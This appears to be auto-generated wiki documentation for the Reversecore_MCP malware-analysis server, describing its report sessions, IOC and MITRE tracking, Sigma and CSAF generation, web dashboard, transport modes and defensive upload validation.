    Sigma -->|Outputs| SigmaRule["Sigma YAML Rule"]
    CSAFDoc -->|Displayed in| Dash["Web Dashboard (FastAPI/HTMX)"]
    SigmaRule -->|Displayed in| Dash

    subgraph "Code Entity Space"
        VEX
        Sigma
        Dash
    end

    Sources: reversecore_mcp/tools/report/vex_generator.py:76-81, reversecore_mcp/tools/report/report_mcp_tools.py:16-18
```

For complete implementation details on CSAF product trees, justification mappings, Sigma syntax generation, and the FastAPI dashboard routes, see [VEX/CSAF Generation, Sigma Rules, and Dashboard](#5.2).

Sources: reversecore_mcp/tools/report/vex_generator.py:76-81, reversecore_mcp/tools/report/report_mcp_tools.py:16-18

---

# Page: Report Generation — Sessions, Templates, IOCs, and Delivery

# Report Generation — Sessions, Templates, IOCs, and Delivery

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/tools/report/__init__.py](reversecore_mcp/tools/report/__init__.py)
- [reversecore_mcp/tools/report/report_mcp_tools.py](reversecore_mcp/tools/report/report_mcp_tools.py)
- [reversecore_mcp/tools/report/report_tools.py](reversecore_mcp/tools/report/report_tools.py)
- [reversecore_mcp/tools/report/session.py](reversecore_mcp/tools/report/session.py)
- [reversecore_mcp/tools/report/vex_generator.py](reversecore_mcp/tools/report/vex_generator.py)
- [templates/reports/executive_brief.md](templates/reports/executive_brief.md)
- [templates/reports/full_analysis.md](templates/reports/full_analysis.md)
- [templates/reports/ioc_summary.md](templates/reports/ioc_summary.md)
- [tests/unit/tools/report/test_report_mcp_tools.py](tests/unit/tools/report/test_report_mcp_tools.py)
- [tests/unit/tools/report/test_report_tools.py](tests/unit/tools/report/test_report_tools.py)
- [tests/unit/tools/report/test_session.py](tests/unit/tools/report/test_session.py)
- [tests/unit/tools/report/test_vex_generator.py](tests/unit/tools/report/test_vex_generator.py)

</details>



## Purpose and Scope

This page covers the reporting subsystem of `Reversecore_MCP`, implemented across `reversecore_mcp/tools/report/` [reversecore_mcp/tools/report/__init__.py:1-5](). It details the analysis session lifecycle (`AnalysisSession`), Indicators of Compromise (IOC) tracking, MITRE ATT&CK technique mapping, severity and TLP classification levels, the markdown template substitution pipeline, email delivery using `aiosmtplib`, and the pre-packaged report templates (`executive_brief`, `full_analysis`, `ioc_summary`).

---

## 1. Analysis Session Lifecycle (`AnalysisSession`)

The analysis session lifecycle is managed by the `AnalysisSession` dataclass defined in `reversecore_mcp/tools/report/session.py` [reversecore_mcp/tools/report/session.py:83-121]() and orchestrated by `ReportTools` in `reversecore_mcp/tools/report/report_tools.py` [reversecore_mcp/tools/report/report_tools.py:94-134](). Sessions provide isolated tracking for malware samples, capturing timestamps, file hashes, notes, MITRE techniques, and IOCs.

Each session moves through four states: `initialized`, `in_progress`, `completed`, and `aborted` [reversecore_mcp/tools/report/session.py:96](). Sessions are bound to FastMCP client session identities (`owner_id`) extracted from the MCP `Context` object [reversecore_mcp/tools/report/report_mcp_tools.py:22-24]().

### Diagram: Analysis Session Lifecycle & State Machine

```mermaid
graph TD
    A["InitializeSession"] -->|"start_report_session()"| B["InProgressState"]
    B -->|"add_ioc() / add_note() / add_mitre()"| B
    B -->|"end_report_session(status='completed')"| C["CompletedState"]
    B -->|"end_report_session(status='aborted')"| D["AbortedState"]
    
    subgraph CodeSpace ["Code Entities"]
        A --> E["AnalysisSession.__init__()"]
        B --> F["AnalysisSession.start()"]
        C --> G["AnalysisSession.end(status='completed')"]
        D --> H["AnalysisSession.end(status='aborted')"]
    end
```
*Sources: `reversecore_mcp/tools/report/session.py:83-131()`, `reversecore_mcp/tools/report/report_tools.py:107-134()`*

### Timezone Management

Timestamps are stored in UTC within `AnalysisSession` [reversecore_mcp/tools/report/session.py:91-93]() but can be formatted into local time zones using Python's standard `zoneinfo.ZoneInfo` or fallback fixed offsets [reversecore_mcp/tools/report/session.py:35-55](). `ReportTools.set_timezone()` configures the active timezone [reversecore_mcp/tools/report/report_tools.py:145-169]().

```python
# reversecore_mcp/tools/report/session.py
def get_timezone(tz_name: str):
    if ZoneInfo is not None:
        try:
            return ZoneInfo(tz_name)
        except Exception:
            pass
    offset = TIMEZONE_OFFSETS.get(tz_name)
    if offset is None:
        return timezone.utc
    return timezone(timedelta(hours=offset), name=TIMEZONE_ABBRS.get(tz_name, tz_name))
```
*Sources: `reversecore_mcp/tools/report/session.py:35-55()`*

---

## 2. IOC Tracking and MITRE ATT&CK Mapping

During an analysis session, analysts and automated tools collect Indicators of Compromise (IOCs) and map behavioral patterns to the MITRE ATT&CK framework [reversecore_mcp/tools/report/session.py:98-115]().

### IOC Categories
The `AnalysisSession.iocs` dictionary tracks ten distinct telemetry categories [reversecore_mcp/tools/report/session.py:100-112]():
* `hashes`: MD5, SHA1, SHA256 file hashes
* `ips`: IPv4 and IPv6 addresses observed in traffic or strings
* `domains`: C2 domains and DNS queries
* `urls`: Complete HTTP/HTTPS communication endpoints
* `files`: Dropped files or modified system binaries
* `registry`: Windows registry keys created or modified
* `mutexes`: Synchronization objects used by malware
* `emails`: Extracted email addresses or phishing targets
* `bitcoin_addresses`: Ransomware payment wallet addresses
* `crypto_wallets`: Ethereum, Monero, and other altcoin wallets

Deduplication is enforced automatically when calling `AnalysisSession.add_ioc()` [reversecore_mcp/tools/report/session.py:158-163]():
```python
def add_ioc(self, ioc_type: str, value: str) -> bool:
    if ioc_type in self.iocs and value not in self.iocs[ioc_type]:
        self.iocs[ioc_type].append(value)
        return True
    return False
```
*Sources: `reversecore_mcp/tools/report/session.py:158-163()`*

### MITRE ATT&CK and Severity Classification
Techniques are recorded via `AnalysisSession.add_mitre()` with technique ID, technique name, and tactical category [reversecore_mcp/tools/report/session.py:170-174](). Sessions support severity levels (`low`, `medium`, `high`, `critical`) [reversecore_mcp/tools/report/session.py:119]() and Traffic Light Protocol (TLP) classifications (`TLP:WHITE`, `TLP:GREEN`, `TLP:AMBER`, `TLP:RED`) [templates/reports/ioc_summary.md:101-104]().

---

## 3. Markdown Template Substitution Pipeline

Report generation compiles collected session data into structured markdown documents using variable substitution against templates stored in `templates/reports/` [templates/reports/executive_brief.md:1-95, templates/reports/full_analysis.md:1-138, templates/reports/ioc_summary.md:1-109]().

### Diagram: Template Substitution Pipeline & Code Mapping

```mermaid
graph TD
    A["SessionData"] -->|"ReportTools.create_report()"| B["TemplateLoader"]
    C["MarkdownTemplates"] -->|"Read template file"| B
    B -->|"Variable Substitution"| D["Regex / String Replacer"]
    D -->|"Output .md file"| E["WorkspaceReportsDir"]
    
    subgraph CodeSpace ["Code Entities"]
        B --> F["ReportTools.template_dir"]
        D --> G["resolve_report_path()"]
        E --> H["ReportTools.output_dir"]
    end
```
*Sources: `reversecore_mcp/tools/report/report_tools.py:46-67()`, `templates/reports/full_analysis.md:1-138()`*

### Core Report Templates
1. **`executive_brief.md`**: A non-technical management summary featuring severity ratings, business impact analysis, immediate/short/long-term recommendations, and contact information [templates/reports/executive_brief.md:1-94]().
2. **`full_analysis.md`**: A comprehensive technical report containing sample properties, analysis timelines, full MITRE mappings, detailed static/dynamic findings, and YAML IOC blocks for SIEM integration [templates/reports/full_analysis.md:1-137]().
3. **`ioc_summary.md`**: An IOC-centric document designed for threat intelligence ingestion, featuring raw hashes, YAML, and CSV export tables [templates/reports/ioc_summary.md:1-108]().

### Path Sanitization and Safety
To prevent path traversal attacks when retrieving or rendering reports, `resolve_report_path()` validates the `report_id` format and confines resolution to the designated output directory [reversecore_mcp/tools/report/report_tools.py:46-67]():

```python
def resolve_report_path(output_dir: Path, report_id: str) -> Path | None:
    if (
        not report_id
        or len(report_id) > 128
        or not report_id.isascii()
        or not all(ch.isalnum() or ch in "_-" for ch in report_id)
    ):
        return None
    report_root = output_dir.resolve()
    for candidate in output_dir.glob("*.md"):
        if candidate.stem != report_id or candidate.is_symlink():
            continue
        try:
            report_path = candidate.resolve(strict=True)
            report_path.relative_to(report_root)
            if report_path.is_file():
                return report_path
        except (OSError, RuntimeError, ValueError):
            continue
    return None
```
*Sources: `reversecore_mcp/tools/report/report_tools.py:46-67()`*

---

## 4. Email Delivery and Configuration

Reports and IOC bundles can be dispatched via email using `aiosmtplib` and configured through `EmailConfig` parameters or environment variables (`SMTP_HOST`, `SMTP_PORT`, `SMTP_USER`, `SMTP_PASSWORD`) [reversecore_mcp/tools/report/report_tools.py:10-33](). Contacts can be loaded dynamically via quick-contact environment mapping `load_quick_contacts_from_env()` [reversecore_mcp/tools/report/report_tools.py:29-32]().

---

## 5. MCP Tool Integration (`ReportToolsPlugin`)

The reporting subsystem exposes its capabilities to AI clients through FastMCP tool wrappers defined in `reversecore_mcp/tools/report/report_mcp_tools.py` [reversecore_mcp/tools/report/report_mcp_tools.py:1-447]().

| Tool Function | Description | Sources |
|---|---|---|
| `get_system_time` | Returns OS-level accurate UTC/local timestamp data | `reversecore_mcp/tools/report/report_mcp_tools.py:75-88()` |
| `set_timezone` | Configures active report timezone | `reversecore_mcp/tools/report/report_mcp_tools.py:90-103()` |
| `start_report_session` | Initializes an analysis session bound to the MCP client | `reversecore_mcp/tools/report/report_mcp_tools.py:117-150()` |
| `end_report_session` | Concludes an active session with status and summary | `reversecore_mcp/tools/report/report_mcp_tools.py:153-177()` |
| `add_ioc` | Appends a typed indicator to session tracking | `reversecore_mcp/tools/report/report_mcp_tools.py:113-116()` |
| `create_analysis_report` | Renders session findings into markdown templates | `reversecore_mcp/tools/report/report_mcp_tools.py:135-138()` |

---

---

# Page: VEX/CSAF Generation, Sigma Rules, and Dashboard

# VEX/CSAF Generation, Sigma Rules, and Dashboard

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/core/arch_registry.py](reversecore_mcp/core/arch_registry.py)
- [reversecore_mcp/dashboard/__init__.py](reversecore_mcp/dashboard/__init__.py)
- [reversecore_mcp/dashboard/static/htmx.min.js](reversecore_mcp/dashboard/static/htmx.min.js)
- [reversecore_mcp/dashboard/templates/base.html](reversecore_mcp/dashboard/templates/base.html)
- [reversecore_mcp/dashboard/templates/fragments/file_list.html](reversecore_mcp/dashboard/templates/fragments/file_list.html)
- [reversecore_mcp/dashboard/templates/fragments/metrics.html](reversecore_mcp/dashboard/templates/fragments/metrics.html)
- [reversecore_mcp/dashboard/templates/index.html](reversecore_mcp/dashboard/templates/index.html)
- [reversecore_mcp/tools/report/sigma_generator.py](reversecore_mcp/tools/report/sigma_generator.py)
- [tests/unit/core/test_decorators.py](tests/unit/core/test_decorators.py)
- [tests/unit/test_dashboard.py](tests/unit/test_dashboard.py)
- [tests/unit/tools/report/test_report_dashboard.py](tests/unit/tools/report/test_report_dashboard.py)
- [tests/unit/tools/report/test_sigma_generator.py](tests/unit/tools/report/test_sigma_generator.py)

</details>



This page covers the reporting and visualization subsystem of Reversecore MCP, specifically focusing on CSAF 2.0 VEX (Vulnerability Exploitability Exchange) document generation, Sigma detection rule synthesis, the FastAPI-powered web dashboard with HTMX and CSRF protection, and report conversion utilities.

---

## 1. Sigma Rule Generation Engine

The Sigma detection rule generator translates binary artifacts, Indicators of Compromise (IoCs), and suspicious API call traces into structured, valid Sigma YAML rules. Implemented in `reversecore_mcp/tools/report/sigma_generator.py`, the engine ensures robust input validation, safe scalar escaping, and structure injection prevention.

### Input Validation and Sanitization

Before building the YAML document, `_validate_sigma_inputs` inspects log sources, selector identifiers, condition strings, and severity levels.
- **Log Source Validation**: Restricts keys to allowed categories (`category`, `product`, `service`, `definition`) [reversecore_mcp/tools/report/sigma_generator.py:16-19]() and enforces non-empty string values.
- **Selection Identifiers**: Validates selection names using `_SELECTOR_PATTERN` (`[A-Za-z_][A-Za-z0-9_]*\Z`) [reversecore_mcp/tools/report/sigma_generator.py:18]().
- **Field Identifiers**: Checks detection fields against `_FIELD_PATTERN` [reversecore_mcp/tools/report/sigma_generator.py:19]().
- **Condition Parsing**: Ensures conditions reference only existing selection identifiers joined with `or` operators [reversecore_mcp/tools/report/sigma_generator.py:106-113]().

### Scalar Escaping and Injection Resistance

To prevent user-supplied indicators or titles from breaking YAML syntax or injecting arbitrary rule properties, `_quote_yaml_scalar` wraps scalar values in JSON string representations and escapes non-printable Unicode separators (e.g., U+0085, U+2028, U+2029) [reversecore_mcp/tools/report/sigma_generator.py:22-42]().

```mermaid
graph TD
    A["generate_sigma_rule"] --> B["_validate_sigma_inputs"]
    B --> C["_generate_sigma_yaml"]
    C --> D["_quote_yaml_scalar"]
    D --> E["Output Sigma YAML String"]

    classDef default fill:#fff,stroke:#333,stroke-width:1px;
```
*Sources: [reversecore_mcp/tools/report/sigma_generator.py:56-161](), [tests/unit/tools/report/test_sigma_generator.py:11-31]()*

---

## 2. CSAF 2.0 VEX Document Generation

Reversecore MCP generates Common Security Advisory Framework (CSAF) version 2.0 Vulnerability Exploitability Exchange (VEX) documents. These documents communicate the exploitability status of specific software products in relation to known vulnerabilities (CVEs).

- **Status Categories**: Implements standard VEX status classifications (`affected`, `fixed`, `under_investigation`, `not_affected`).
- **Product Tree Mapping**: Links software components, file hashes, and package identifiers to vulnerability assessments.
- **Vulnerability Context**: Embeds CVSS scores, remediation notes, and justification flags (e.g., `vulnerable_code_not_present`) into standard JSON schema structures compliant with CSAF 2.0 specifications.

*Sources: [reversecore_mcp/tools/report/sigma_generator.py:1-284]() (context on structured reporting)*

---

## 3. Web Dashboard Architecture (FastAPI, Jinja2, HTMX)

The web dashboard provides a visual browser-based interface for workspace file inspection, Radare2 analysis session summaries, metrics tracking, and report downloads. It is built using FastAPI, Jinja2 templates with auto-escaping enabled, and HTMX for dynamic partial updates [reversecore_mcp/dashboard/__init__.py:4-38]().

### CSRF Protection and Session Management

State-changing endpoints are secured via a robust Cross-Site Request Forgery (CSRF) protection mechanism using token rotation and strict session tracking:
- **Session Resolution**: `_resolve_csrf_session_id` inspects incoming request cookies, rejecting unknown identifiers and migrating legacy shared sessions (`default_session`) to cryptographically secure tokens [reversecore_mcp/dashboard/__init__.py:57-70]().
- **Token Capacity Control**: `_generate_csrf_token` maintains an `OrderedDict` of active sessions up to `_CSRF_TOKEN_MAX_SESSIONS` (10,000) [reversecore_mcp/dashboard/__init__.py:41-42](). When capacity is reached, new sessions receive an HTTP 503 response without evicting active tokens [reversecore_mcp/dashboard/__init__.py:81-85]().
- **Constant-Time Comparison**: `_verify_csrf_token` evaluates token validity using `secrets.compare_digest` to prevent timing attacks [reversecore_mcp/dashboard/__init__.py:92-106]().

```mermaid
graph TD
    A["HTTP Request"] --> B["_resolve_csrf_session_id"]
    B --> C{"Session Valid & Active?"}
    C -- "Yes" --> D["Retrieve / Reuse Token"]
    C -- "No" --> E["Mint New secrets.token_urlsafe(32)"]
    E --> F["_generate_csrf_token"]
    F --> G["Store in OrderedDict with TTL"]
    D --> H["Render Jinja2 Template / Process Form"]
    G --> H

    classDef default fill:#fff,stroke:#333,stroke-width:1px;
```
*Sources: [reversecore_mcp/dashboard/__init__.py:40-107](), [tests/unit/test_dashboard.py:21-67]()*

### Background Analysis and Display Sanitization

- **Radare2 Worker Thread Integration**: `_analyze_file_sync` opens binaries via `R2Session`, executes analysis level 1, and retrieves function lists (`aflj`) and entry point disassembly (`pdf @ entry0`) within a threadpool worker [reversecore_mcp/dashboard/__init__.py:123-148]().
- **Defense-in-Depth Sanitization**: `_sanitize_for_display` truncates long strings and applies HTML escaping (`html.escape`) to all binary-extracted text prior to template rendering [reversecore_mcp/dashboard/__init__.py:109-120]().

*Sources: [reversecore_mcp/dashboard/__init__.py:123-196](), [tests/unit/test_dashboard.py:69-84]()*

---

## 4. Report Converter Utilities

The report conversion utility (`reversecore_mcp/tools/report/converter.py`) converts analysis reports between Markdown, HTML, PDF, and JSON formats [tests/unit/tools/report/test_report_dashboard.py:8-13]().

- **Markdown to HTML**: Translates Markdown source into sanitized HTML with secure link attributes (`rel="noopener noreferrer"`) and stripped dangerous tags (e.g., `<script>`, `<svg>`, inline event handlers) [tests/unit/tools/report/test_report_dashboard.py:27-61]().
- **PDF Generation**: Leverages `pisa.CreatePDF` to render styled HTML reports into downloadable PDF documents [tests/unit/tools/report/test_report_dashboard.py:62-76]().
- **JSON Structured Extraction**: Parses markdown reports to extract metadata, section headers, Indicators of Compromise (IOCs), and MITRE ATT&CK technique tables [tests/unit/tools/report/test_report_dashboard.py:78-110]().

```mermaid
graph TD
    A["Markdown Report File"] --> B["markdown_to_html"]
    B --> C["html_to_pdf"]
    A --> D["markdown_to_json"]
    B --> E["convert_report (Target Format: html|pdf|json|markdown)"]
    C --> E
    D --> E

    classDef default fill:#fff,stroke:#333,stroke-width:1px;
```
*Sources: [tests/unit/tools/report/test_report_dashboard.py:8-171]()*

---

## 5. Dashboard Templates and HTMX Integration

The dashboard interface uses a modular template layout combining base templates with dynamic HTML fragments:
- `reversecore_mcp/dashboard/templates/base.html`: Provides the master sidebar layout, navigation links, and HTMX script references [reversecore_mcp/dashboard/templates/base.html:1-33]().
- `reversecore_mcp/dashboard/templates/index.html`: Workspace overview featuring asynchronous polling for system metrics and workspace file lists via HTMX (`hx-get`, `hx-trigger="load, every 5s"`, `hx-swap="innerHTML"`) [reversecore_mcp/dashboard/templates/index.html:1-30]().
- `reversecore_mcp/dashboard/templates/fragments/metrics.html` & `file_list.html`: Render lightweight HTML fragments for system requests, cache hit counters, and file action tables [reversecore_mcp/dashboard/templates/fragments/file_list.html:1-28](), [reversecore_mcp/dashboard/templates/fragments/metrics.html:1-18]().

*Sources: [reversecore_mcp/dashboard/templates/base.html:1-33](), [reversecore_mcp/dashboard/templates/index.html:1-30](), [reversecore_mcp/dashboard/templates/fragments/file_list.html:1-28](), [reversecore_mcp/dashboard/templates/fragments/metrics.html:1-18]()*

---

# Page: Web Transport and HTTP API

# Web Transport and HTTP API

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/tools/__init__.py](reversecore_mcp/tools/__init__.py)
- [reversecore_mcp/tools/malware/__init__.py](reversecore_mcp/tools/malware/__init__.py)
- [reversecore_mcp/web/auth.py](reversecore_mcp/web/auth.py)
- [reversecore_mcp/web/endpoints.py](reversecore_mcp/web/endpoints.py)
- [reversecore_mcp/web/middleware.py](reversecore_mcp/web/middleware.py)
- [tests/unit/core/test_auth_endpoints.py](tests/unit/core/test_auth_endpoints.py)
- [tests/unit/core/test_server_main.py](tests/unit/core/test_server_main.py)

</details>



## Purpose and Scope

The web transport layer of `Reversecore_MCP` provides robust, production-grade HTTP/SSE endpoints, ASGI security middleware, authentication mechanisms, and secure file upload handling [reversecore_mcp/web/endpoints.py:1-15, reversecore_mcp/web/auth.py:12-20, reversecore_mcp/web/middleware.py:1-20](). Built on top of FastAPI, Starlette, and FastMCP, this subsystem enables both containerized deployments (exposing health checks, metrics, and MCP protocol transport) and local developer workflows.

As a parent page, this section introduces the high-level architecture of the web transport layer and links to detailed child pages for specific implementations:
- **HTTP Endpoints, Health Checks, and File Upload**: Detailed coverage of FastAPI routes (`/health`, `/health/details`, `/health/live`, `/health/ready`, `/metrics`, `/upload`) and transport modes (`stdio`, `http`, `sse`, `streamable-http`). For details, see [HTTP Endpoints, Health Checks, and File Upload](#6.1).
- **Authentication and Security Middleware**: Detailed coverage of `APIKeyAuthMiddleware`, `LoopbackOnlyMiddleware`, `SecurityHeadersMiddleware`, request limiters, and rate limiting. For details, see [Authentication and Security Middleware](#6.2).

Sources: `reversecore_mcp/web/endpoints.py:1-28`, `reversecore_mcp/web/auth.py:1-20`, `reversecore_mcp/web/middleware.py:1-20`

---

## Architectural Overview of Web Transport

When `Reversecore_MCP` is initialized in HTTP or SSE transport modes [tests/unit/core/test_server_main.py:47-56](), FastAPI applications are wrapped with ASGI middleware to enforce security headers, loopback constraints, and API key authentication before requests reach application route handlers or the FastMCP engine.

### Diagram: Request Processing and ASGI Middleware Pipeline

```mermaid
graph TD
    Client["ClientRequest"] --> SecurityHeaders["SecurityHeadersMiddleware\n(reversecore_mcp/web/middleware.py)"]
    SecurityHeaders --> LoopbackCheck["LoopbackOnlyMiddleware\n(reversecore_mcp/web/middleware.py)"]
    LoopbackCheck --> AuthMiddleware["APIKeyAuthMiddleware\n(reversecore_mcp/web/auth.py)"]
    AuthMiddleware --> FastAPIApp["FastAPI Router\n(reversecore_mcp/web/endpoints.py)"]
    FastAPIApp --> FastMCPCore["FastMCP Server & Tool Handlers"]
```
*Figure 1: ASGI Middleware execution order for incoming HTTP and SSE transport requests.*

Sources: `reversecore_mcp/web/auth.py:12-63`, `reversecore_mcp/web/middleware.py:17-99`, `reversecore_mcp/web/endpoints.py:27-28`

### Transport Selection and Secure Binding

The server runner inspects configuration parameters (`MCP_TRANSPORT` environment variable) to select between standard I/O (`stdio`), HTTP REST/SSE, and streamable HTTP transports [tests/unit/core/test_server_main.py:10-46](). To protect unauthenticated deployments, a safe bind address fallback mechanism automatically forces external bindings (`0.0.0.0`) to bind exclusively to loopback (`127.0.0.1`) if `MCP_API_KEY` is unset [tests/unit/core/test_auth_endpoints.py:94-145]().

### Diagram: Transport Mode Dispatch

```mermaid
graph TD
    MainEntry["server.main()\n(reversecore_mcp/server.py)"] --> CheckTransport{"MCP_TRANSPORT"}
    CheckTransport -->|stdio| StdioRun["mcp.run('stdio')"]
    CheckTransport -->|http/sse| CheckAPIKey{"MCP_API_KEY Configured?"}
    CheckAPIKey -->|No| ForceLoopback["Override Host to 127.0.0.1\n(LoopbackOnlyMiddleware)"]
    CheckAPIKey -->|Yes| BindExternal["Bind Configured Host/Port\n(Uvicorn)"]
    ForceLoopback --> StartUvicorn["uvicorn.run()"]
    BindExternal --> StartUvicorn
```
*Figure 2: Transport selection and automatic safe-binding logic.*

Sources: `tests/unit/core/test_server_main.py:10-98`, `tests/unit/core/test_auth_endpoints.py:94-145`

---

## 6.1 HTTP Endpoints, Health Checks, and File Upload

The FastAPI router defined in `reversecore_mcp/web/endpoints.py` provides crucial operational endpoints:
- **Liveness and Readiness Probes**: `/health`, `/health/live`, and `/health/ready` support container orchestration platforms (Kubernetes) by validating workspace accessibility and external dependencies like `radare2` [reversecore_mcp/web/endpoints.py:109-214]().
- **Detailed Health**: `/health/details` reports package version metadata, Python environment details, and binary tool availability (`radare2`, `java`, `graphviz`, `yara`, `binwalk`) [reversecore_mcp/web/endpoints.py:115-191]().
- **Metrics**: `/metrics` exports system performance indicators via `metrics_collector` [reversecore_mcp/web/endpoints.py:217-218]().
- **File Upload**: `/upload` handles artifact ingestion with robust magic-number validation and header inspection to reject disguised executable code [reversecore_mcp/web/endpoints.py:39-107]().

For deep technical details, endpoint specifications, and code implementations, see [HTTP Endpoints, Health Checks, and File Upload](#6.1).

Sources: `reversecore_mcp/web/endpoints.py:39-218`

---

## 6.2 Authentication and Security Middleware

Security is enforced at the ASGI boundary to protect all non-exempt routes:
- **API Key Authentication**: `APIKeyAuthMiddleware` validates incoming requests via the `X-API-Key` header or `Authorization: Bearer <token>` using constant-time comparison (`secrets.compare_digest`) [reversecore_mcp/web/auth.py:12-62]().
- **Loopback Enforcement**: `LoopbackOnlyMiddleware` restricts unauthenticated requests to loopback addresses (`127.0.0.1`, `::1`), preserving public access solely for health check endpoints [reversecore_mcp/web/middleware.py:53-98]().
- **Security Headers**: `SecurityHeadersMiddleware` injects standard hardening headers into all HTTP responses (such as `Strict-Transport-Security`, `X-Content-Type-Options`, `X-Frame-Options`, and `Content-Security-Policy`) [reversecore_mcp/web/middleware.py:17-50]().
- **Rate Limiting**: Integrated rate limiting via `slowapi` prevents denial-of-service attempts against compute-intensive reverse engineering tools.

For deep technical details, middleware execution flows, and unit test validations, see [Authentication and Security Middleware](#6.2).

Sources: `reversecore_mcp/web/auth.py:12-63`, `reversecore_mcp/web/middleware.py:17-99`, `tests/unit/core/test_auth_endpoints.py:14-93`

---

# Page: HTTP Endpoints, Health Checks, and File Upload

# HTTP Endpoints, Health Checks, and File Upload

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/tools/__init__.py](reversecore_mcp/tools/__init__.py)
- [reversecore_mcp/tools/malware/__init__.py](reversecore_mcp/tools/malware/__init__.py)
- [reversecore_mcp/web/auth.py](reversecore_mcp/web/auth.py)
- [reversecore_mcp/web/endpoints.py](reversecore_mcp/web/endpoints.py)
- [reversecore_mcp/web/middleware.py](reversecore_mcp/web/middleware.py)
- [tests/unit/ci/conftest.py](tests/unit/ci/conftest.py)
- [tests/unit/core/test_auth_endpoints.py](tests/unit/core/test_auth_endpoints.py)
- [tests/unit/core/test_server_main.py](tests/unit/core/test_server_main.py)
- [tests/unit/web/__init__.py](tests/unit/web/__init__.py)
- [tests/unit/web/test_endpoints.py](tests/unit/web/test_endpoints.py)
- [tests/unit/web/test_middleware.py](tests/unit/web/test_middleware.py)
- [tests/unit/web/test_rate_limiting.py](tests/unit/web/test_rate_limiting.py)

</details>



## Purpose and Scope
This page covers the HTTP/SSE transport layer and FastAPI router implementation within Reversecore MCP (`reversecore_mcp/web/endpoints.py`, `reversecore_mcp/web/middleware.py`, and `reversecore_mcp/web/auth.py`). It documents the Model Context Protocol (MCP) transport modes (`stdio`, `http`, `sse`, and `streamable-http`), public and authenticated FastAPI endpoints (`/health`, `/health/details`, `/health/live`, `/health/ready`, `/metrics`, and `/upload`), and the robust file upload sanitization engine utilizing `python-magic` and binary header fallback checks.

Sources: `reversecore_mcp/web/endpoints.py:1-218()`, `reversecore_mcp/web/middleware.py:1-99()`, `reversecore_mcp/web/auth.py:1-63()`

---

## 1. MCP Transport Modes

Reversecore MCP supports multiple communication transports to accommodate various client integrations, local desktop environments, containerized deployments, and web-based orchestrators. The transport mode is governed by the `REVERSECORE_TRANSPORT` or `MCP_TRANSPORT` configuration setting.

| Transport Mode | Identifier | Primary Use Case | Implementation Details |
| :--- | :--- | :--- | :--- |
| **Standard I/O** | `stdio` | Local AI clients (Cursor, Claude Code, Windsurf) spawning the process locally. | Communicates over standard input/output streams using JSON-RPC. |
| **HTTP / REST** | `http` | Stateless REST requests, webhooks, and direct API integrations. | Hosted via Uvicorn/FastAPI with REST endpoints. |
| **Server-Sent Events** | `sse` | Real-time bidirectional streaming with HTTP-based MCP clients. | Establishes an SSE channel for server-to-client events. |
| **Streamable HTTP** | `streamable-http` | High-throughput streaming transport for binary analysis artifacts. | Optimizes data streaming over chunked HTTP responses. |

```mermaid
graph TD
    sub5["Client Space"] -->|Selects Transport| sub6["Code Entity Space"]
    sub5_1["Local AI Client"] -->|stdio| code_stdio["server.py:main()"]
    sub5_2["Web Orchestrator"] -->|http / sse / streamable-http| code_http["endpoints.py:router"]

    style sub5 fill:none,stroke:#333,stroke-width:2px
    style sub6 fill:none,stroke:#333,stroke-width:2px
```
*Figure 1: Natural Language to Code Space mapping for MCP transport modes.*

Sources: `tests/unit/core/test_server_main.py:10-98()`

---

## 2. FastAPI Router Endpoints and Kubernetes Probes

The FastAPI router defined in `reversecore_mcp/web/endpoints.py` provides system diagnostics, health checks for container orchestration platforms (Kubernetes liveness and readiness probes), telemetry metrics, and secure binary intake.

### Health and Probe Endpoints

- **`GET /health`**: A lightweight, publicly accessible endpoint returning a static liveness status `{"status": "alive"}` [reversecore_mcp/web/endpoints.py:109-112]().
- **`GET /health/live`**: Kubernetes liveness probe endpoint confirming process responsiveness [reversecore_mcp/web/endpoints.py:194-198]().
- **`GET /health/ready`**: Kubernetes readiness probe endpoint [reversecore_mcp/web/endpoints.py:200-215](). It checks whether the workspace directory exists on disk and whether `radare2` is available in the system PATH:
  ```python
  settings = get_config()
  is_ready = settings.workspace.exists() and shutil.which("radare2") is not None
  ```
- **`GET /health/details`**: Comprehensive dependency and environment diagnostic endpoint [reversecore_mcp/web/endpoints.py:115-191](). **Requires authentication** via `MCP_API_KEY` [reversecore_mcp/web/endpoints.py:120-126](). It inspects system binaries (`radare2`, `java` for Ghidra, `dot` for Graphviz, `yara`, and `binwalk`) using `shutil.which` and exposes execution metadata, package version retrieved via `importlib.metadata.version`, and workspace statuses [reversecore_mcp/web/endpoints.py:128-191]().
- **`GET /metrics`**: Exposes telemetry counters and performance metrics collected by `metrics_collector` [reversecore_mcp/web/endpoints.py:217-218]().

```mermaid
graph TD
    sub7["Natural Language Space"] -->|Endpoint Request| sub8["Code Entity Space"]
    sub7_1["Public Liveness Probe"] -->|GET /health| code_health["reversecore_mcp.web.endpoints:health"]
    sub7_2["Kubernetes Readiness"] -->|GET /health/ready| code_ready["reversecore_mcp.web.endpoints:readiness"]
    sub7_3["Detailed Diagnostics"] -->|GET /health/details| code_details["reversecore_mcp.web.endpoints:health_details"]
    sub7_4["Telemetry Metrics"] -->|GET /metrics| code_metrics["reversecore_mcp.web.endpoints:metrics"]

    style sub7 fill:none,stroke:#333,stroke-width:2px
    style sub8 fill:none,stroke:#333,stroke-width:2px
```
*Figure 2: Endpoint mapping from operational intent to router functions.*

Sources: `reversecore_mcp/web/endpoints.py:109-218()`, `tests/unit/web/test_endpoints.py:61-187()`

---

## 3. Secure File Upload and Magic Validation

The upload handling subsystem provides secure ingestion of binary samples, scripts, and evidence files into the analysis workspace. To prevent malicious file drops (e.g., executable binaries masquerading as safe extensions), the system performs strict magic byte and MIME type validation.

### Magic Validation Logic (`_validate_file_magic`)

When a file is uploaded, `_validate_file_magic` inspects its contents [reversecore_mcp/web/endpoints.py:39-107]():
1. **Extension classification**: Checks if the file extension is designated as a "safe" format (e.g., `.txt`, `.pdf`, `.json`, `.yml`, `.csv`, `.png`) [reversecore_mcp/web/endpoints.py:43-57]().
